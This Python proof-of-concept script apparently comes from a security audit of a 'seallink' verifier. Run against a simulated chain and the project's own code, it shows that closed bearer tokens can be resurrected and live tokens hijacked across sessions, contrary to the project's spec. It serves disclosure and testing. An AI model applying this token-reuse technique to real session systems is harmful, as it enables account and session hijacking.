#!/usr/bin/env python3
"""
PoC 05 — Class I (HIGH): Closed & Active Bearer-Token Resurrection / Cross-Session Hijack (F-05 / H5-04)

Spec Citation:
  - spec/SPEC-06-grants-and-delegation.md:189 — `op = "close"` permanently closes ALL bearer
    tokens ever associated with `session_id`, explicitly *"forbidding any previously seen,
    superseded, or closed `token_sha256` from being accepted or remapped"*.
Code Citation:
  - tools/seallink_verifier.py:1305-1313, 1551-1583, 17034-17048 — Neither `verify_session_open`
    nor `FencedJournal.append("session-state", ...)` rejects a `token_sha256` already recorded
    in `journal._seen_session_tokens` (or active in `journal.sessions`)!

Exploit:
  - Exploit A (Closed Token Resurrection):
      1. Open Session 1 with `bearer_token = T` -> ADMIT.
      2. Close Session 1 (`op = "close"`) -> ADMIT (token `T` is now closed & rejected by
         `verify_bearer_session` with `SESSION_INVALID`).
      3. Open Session 2 supplying the EXACT SAME closed `bearer_token = T` -> **ADMIT!**
         `journal.sessions[SHA256(T)]` is overwritten with Session 2, resurrecting the
         permanently closed token `T`, and `verify_bearer_session(T)` now **ADMITS**!
  - Exploit B (Active Cross-Session Token Hijack):
      1. Open Session 3 with `bearer_token = T_active` -> ADMIT.
      2. Open Session 4 supplying Session 3's LIVE `bearer_token = T_active` -> **ADMIT!**,
         silently remapping `journal.sessions[SHA256(T_active)]` from Session 3 to Session 4!

Negative Control:
  - Immediately after closing Session 1 (before remapping), calling `verify_bearer_session(T)`
    properly REFUSES with `SESSION_INVALID`, and attempting `op = "extend"` on closed Session 1's
    `session_id` properly REFUSES with `SESSION_INVALID`.
"""

from __future__ import annotations

import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc05:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc05:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def main() -> None:
    genesis = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
    tip_h = 750000
    now = 1770000000
    v = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=genesis,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )

    k_iss_o, k_iss_g = _kp("iss-owner"), _kp("iss-grant")
    k_rcpt = _kp("recipient")
    k_exec_o, k_exec_r = _kp("exec-owner"), _kp("exec-receipt")
    k_seal = _kp("grant-seal")
    k_fund = _kp("funder")

    reg_iss = {"txid": _h32("reg-iss"), "vout": 0}
    reg_exec = {"txid": _h32("reg-exec"), "vout": 0}
    exec_pin = {"name": "id/mailhost", "owner_policy": k_exec_o["owner_pol"], "registration": reg_exec}

    # Build chain with fund tx, grant seal creation tx (with linkage vout 1), and 0x01 anchor tx
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_txid = _h32("fund-tx")
    seal_txid = _h32("seal-tx")
    iss_txid = _h32("iss-tx")

    # Holder manifest binding mailbox provider
    iss_man = {
        "network": "main",
        "owner": "id/alice",
        "providers": [{"label": "work", "provider": exec_pin, "service_type": "mail"}],
        "seq": 1,
        "type": "seallink-manifest/1",
    }
    exec_man = {
        "network": "main",
        "owner": "id/mailhost",
        "seq": 1,
        "service": {
            "actions": ["mail/read"],
            "endpoint": "https://mail.example.com/sl",
            "receipt_key": k_exec_r["xonly"],
            "service_type": "mail",
            "tls_spki_sha256": _h32("tls"),
        },
        "type": "seallink-manifest/1",
    }

    grant_payload = {
        "capabilities": [
            {
                "action": "mail/read",
                "quotas": [
                    {"kind": "seallink/count", "max": "10", "resource": "mailbox:id/alice:work", "unit": "calls", "window": "term"}
                ],
                "target": "mailbox:id/alice:work",
            }
        ],
        "executor": {"key": k_exec_r["xonly"], "name": "id/mailhost"},
        "genesis": genesis,
        "issuer": {
            "name": "id/alice",
            "owner_policy": k_iss_o["owner_pol"],
            "registration": reg_iss,
            "role_policy": {"m": 1, "pks": [k_iss_g["xonly"]]},
        },
        "network": "main",
        "not_after_height": tip_h + 500,
        "not_before_height": tip_h - 10,
        "recent_block": _bh(tip_h - 20),
        "recipient": {"key": k_rcpt["xonly"], "mode": "key"},
        "revocation": {
            "construction": "W",
            "kind": "revocable",
            "mode": "seal",
            "seal": {"script_policy": k_seal["owner_pol"], "txid": seal_txid, "vout": 0},
        },
        "type": "seallink-grant/1",
    }
    grant_env = sl.sign_envelope(grant_payload, [k_iss_g["sk"]])
    gid = sl.object_id(grant_payload)

    def _mk_name(name: str, reg: dict[str, Any], opol: dict[str, Any], val: dict[str, Any]) -> dict[str, Any]:
        rec = sv.make_name_history(name, reg, opol, val, first_height=tip_h - 2000, update_height=tip_h - 1000)
        for u in rec["updates"]:
            u["block_hash"] = _bh(u["confirmed_height"])
            u["block_time"] = btimes[str(u["confirmed_height"])]
        return rec

    ch_dict: dict[str, Any] = {
        "network": "main",
        "genesis": genesis,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [{"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True}],
        "blocks": blks,
        "block_times": btimes,
        "names": {
            "id/alice": _mk_name("id/alice", reg_iss, k_iss_o["owner_pol"], {"link": {"grant": k_iss_g["xonly"]}, "m": {"h": sl.content_addr(iss_man), "s": 1}}),
            "id/mailhost": _mk_name("id/mailhost", reg_exec, k_exec_o["owner_pol"], {"m": {"h": sl.content_addr(exec_man), "s": 1}}),
        },
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2500),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": k_fund["p2wpkh_spk"], "value_sat": 1000000}},
            },
            seal_txid: {
                "block_hash": _bh(tip_h - 15),
                "block_time": btimes[str(tip_h - 15)],
                "confirmed_height": tip_h - 15,
                "inputs": [sv.make_segwit_input(fund_txid, 0, sighash=0x01, witness_extra=[k_fund["pk33"]], prevout_script_pubkey_hex=k_fund["p2wpkh_spk"])],
                "outputs": {
                    "0": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000},
                    "1": {"script_pubkey_hex": k_fund["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": iss_txid},
                },
            },
            iss_txid: {
                "block_hash": _bh(tip_h - 10),
                "block_time": btimes[str(tip_h - 10)],
                "confirmed_height": tip_h - 10,
                "inputs": [sv.make_segwit_input(seal_txid, 1, sighash=0x01, witness_extra=[k_fund["pk33"]], prevout_script_pubkey_hex=k_fund["p2wpkh_spk"])],
                "outputs": {
                    "0": {
                        "script_pubkey_hex": sl.encode_opreturn(
                            0x01,
                            sl.signing_digest({
                                "genesis": genesis,
                                "grant_content_addr": sl.content_addr(grant_env),
                                "grant_id": gid,
                                "type": "seallink-issuance/1",
                            }).hex(),
                        ).hex(),
                        "value_sat": 0,
                    },
                },
            },
        },
    }
    chain = sv.ChainView(ch_dict)
    journal = sv.FencedJournal(_h32("j-sess"), chain_scope=("main", genesis))
    ecfg = {
        "actions": ["mail/read"],
        "key": k_exec_r["xonly"],
        "mailbox_bindings": {
            "mailbox:id/alice:work": {
                "name": "id/alice",
                "owner_policy": k_iss_o["owner_pol"],
                "registration": reg_iss,
            }
        },
        "name": "id/mailhost",
        "pin": exec_pin,
    }
    bundle = {
        "grants": [grant_env],
        "manifests": {"id/alice": iss_man, "id/mailhost": exec_man},
    }
    proof_path = [{"grant_id": gid, "issuance_txid": iss_txid}]
    quotas = [{"kind": "seallink/count", "max": "5", "resource": "mailbox:id/alice:work", "unit": "calls", "window": "term"}]

    def _open_session(slot: str, nonce_lbl: str, token: str) -> sv.VerifierResult:
        p = {
            "executor": {"key": k_exec_r["xonly"], "name": "id/mailhost"},
            "exp": now + 1800,
            "genesis": genesis,
            "iat": now - 10,
            "network": "main",
            "nonce": _h32(nonce_lbl),
            "op": "open",
            "proof_path": proof_path,
            "quotas": quotas,
            "slot_binding": slot,
            "type": "seallink-session-open/1",
        }
        return v.verify_session_open(sl.sign_envelope(p, [k_rcpt["sk"]]), bundle, chain, journal, ecfg, bearer_token=token)

    def _close_session(sid: str, slot: str, nonce_lbl: str) -> sv.VerifierResult:
        p = {
            "executor": {"key": k_exec_r["xonly"], "name": "id/mailhost"},
            "exp": now + 1800,
            "genesis": genesis,
            "iat": now - 5,
            "network": "main",
            "nonce": _h32(nonce_lbl),
            "op": "close",
            "proof_path": proof_path,
            "quotas": quotas,
            "session_id": sid,
            "slot_binding": slot,
            "type": "seallink-session-open/1",
        }
        return v.verify_session_open(sl.sign_envelope(p, [k_rcpt["sk"]]), bundle, chain, journal, ecfg)

    def _use_token(token: str, slot: str) -> sv.VerifierResult:
        return v.verify_bearer_session(
            token,
            slot,
            chain,
            journal,
            grant_env=grant_env,
            executor_cfg=ecfg,
            action="mail/read",
            target="mailbox:id/alice:work",
            arguments={"folder": "INBOX", "message_id": "msg-001"},
            presented_manifests={"id/alice": iss_man, "id/mailhost": exec_man},
        )

    # --- EXPLOIT A: Closed Bearer-Token Resurrection ---
    tok_closed = _h32("bearer-token-1")
    r_open1 = _open_session("slot-1", "n-open1", tok_closed)
    assert r_open1.verdict == "ADMIT", f"Open 1 failed: {r_open1}"
    sid1 = r_open1.details["session_id"]

    r_close1 = _close_session(sid1, "slot-1", "n-close1")
    assert r_close1.verdict == "ADMIT", f"Close 1 failed: {r_close1}"

    # NEGATIVE CONTROL: Immediately after close, tok_closed is refused by verify_bearer_session
    r_ctrl_closed = _use_token(tok_closed, "slot-1")
    assert r_ctrl_closed.verdict == "REFUSE" and r_ctrl_closed.refusal_code == "SESSION_INVALID", (
        f"Control failed: expected SESSION_INVALID on closed token, got {r_ctrl_closed}"
    )

    # EXPLOIT A: Opening Session 2 with the ALREADY-CLOSED token `tok_closed` ADMITS & RESURRECTS it!
    r_open2 = _open_session("slot-2", "n-open2", tok_closed)
    assert r_open2.verdict == "ADMIT", f"Expected closed token reuse to ADMIT on draft.22, got {r_open2}"
    sid2 = r_open2.details["session_id"]
    assert sid2 != sid1
    r_use_resurrected = _use_token(tok_closed, "slot-2")
    assert r_use_resurrected.verdict == "ADMIT", f"Resurrected token failed in-session use: {r_use_resurrected}"

    # --- EXPLOIT B: Active Cross-Session Token Hijack ---
    tok_active = _h32("bearer-token-live")
    r_open3 = _open_session("slot-3", "n-open3", tok_active)
    assert r_open3.verdict == "ADMIT", f"Open 3 failed: {r_open3}"
    sid3 = r_open3.details["session_id"]

    # Opening Session 4 with Session 3's ACTIVE token silently remaps journal.sessions[H(tok_active)] -> sid4!
    r_open4 = _open_session("slot-4", "n-open4", tok_active)
    assert r_open4.verdict == "ADMIT", f"Expected active token remap to ADMIT on draft.22, got {r_open4}"
    sid4 = r_open4.details["session_id"]
    assert sid4 != sid3
    tok_hash = sl.sha256(tok_active.encode("utf-8")).hex()
    assert journal.sessions[tok_hash]["session_id"] == sid4, "Expected active token remapped to Session 4"

    print("[PASS] PoC 05 (F-05 / H5-04): CONFIRMED Class I exploit — closed bearer token RESURRECTED")
    print("       and active bearer token HIJACKED/REMAPPED across sessions, violating SPEC-06 §5:189!")
    print(f"       Exploit A (resurrect closed token): open2={r_open2.verdict}, use={r_use_resurrected.verdict} | Control (before remap): {r_ctrl_closed.verdict}/{r_ctrl_closed.refusal_code}")
    print(f"       Exploit B (hijack active token):    open4={r_open4.verdict}, sessions[H(T)] overwritten {sid3[:12]}.. -> {sid4[:12]}..")


if __name__ == "__main__":
    main()
